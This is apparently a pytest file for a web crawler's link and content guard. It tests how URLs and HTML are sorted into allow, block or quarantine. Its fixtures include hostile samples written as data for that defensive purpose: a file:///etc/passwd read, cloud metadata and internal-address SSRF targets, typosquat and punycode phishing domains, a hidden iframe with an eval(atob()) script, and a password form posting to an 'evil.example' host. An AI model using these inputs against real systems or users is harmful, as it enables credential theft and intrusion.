import asyncio

import pytest

from scrapedemo.linkguard import ALLOW, BLOCK, QUARANTINE, LinkGuard
from tests.test_pipeline import crawl, n_items

g = LinkGuard(bad_hosts={"known-phish.example"})


@pytest.mark.parametrize("url,expected", [
    ("https://books.toscrape.com/catalogue/page-2.html", ALLOW),
    ("https://storage.googleapis.com/bucket/file.csv", ALLOW),           # real brand-owned domain
    ("https://www.mainstream.com/", ALLOW),                              # contains 'steam', not a lure
    ("https://en.wikipedia.org/wiki/Phishing", ALLOW),
    ("javascript:alert(document.cookie)", BLOCK),
    ("data:text/html;base64,PHNjcmlwdD4=", BLOCK),
    ("file:///etc/passwd", BLOCK),
    ("http://169.254.169.254/latest/meta-data/", BLOCK),                 # cloud credentials
    ("http://10.0.0.8/admin", BLOCK),
    ("http://localhost:6379/", BLOCK),
    ("https://www.google.com@evil.example/", BLOCK),                     # real host after '@'
    ("https://cdn.example.org/update/setup.exe", BLOCK),
    ("https://known-phish.example/login", BLOCK),                        # threat feed
    ("https://paypa1.com/signin", QUARANTINE),                           # typosquat
    ("https://rnicrosoft.com/", QUARANTINE),                             # rn looks like m
    ("https://xn--pypal-4ve.com/", QUARANTINE),                          # Cyrillic а in "pаypal"
    ("https://www.paypal.com.account-verify.xyz/", QUARANTINE),          # brand in subdomain
    ("https://ledger-wallet-recovery.com/", QUARANTINE),                 # brand + lure word
])
def test_link_verdicts(url, expected):
    assert g.check_url(url).verdict == expected, g.check_url(url).reasons


def test_content_checks():
    u = "https://site.example/page.html"
    assert g.check_content(u, b"MZ\x90\x00 ...").verdict == BLOCK
    assert g.check_content(u, b"PK\x03\x04 zip").verdict == BLOCK
    bad = ("<iframe src='https://ads.evil.example/' width=0 height=0></iframe>"
           "<script>eval(atob('YWxlcnQoMSk='))</script>")
    assert g.check_content(u, bad).verdict == QUARANTINE
    phish = ("<form action='https://collect.evil.example/p'><input name=u>"
             "<input type='password' name=p></form>")
    assert "password form posts to another site" in g.check_content(u, phish).reasons[0]
    assert g.check_content(u, "<html><body><p>normal page</p></body></html>").verdict == ALLOW


def test_dns_rebinding_blocked():
    class Loop:                     # a public-looking name whose DNS answer is internal
        async def getaddrinfo(self, host, port, type=0):
            return [(2, 1, 6, "", ("10.1.2.3", 0))]
    v = asyncio.run(g.check_resolved("https://innocent.example/x", Loop()))
    assert v.verdict == BLOCK and "10.1.2.3" in v.reasons[0]


def test_crawler_never_requests_traps_and_stores_nothing_from_them(tmp_path):
    site, store = crawl(tmp_path, pages=10, seed_all=True)
    assert "/download/invoice.exe" not in site.stats.trap_hits            # never requested
    assert n_items(store) == 10 * 50                                       # real pages intact
    stages = {r[0] for r in store.db.execute("SELECT stage FROM quarantine")}
    assert {"link"} <= stages
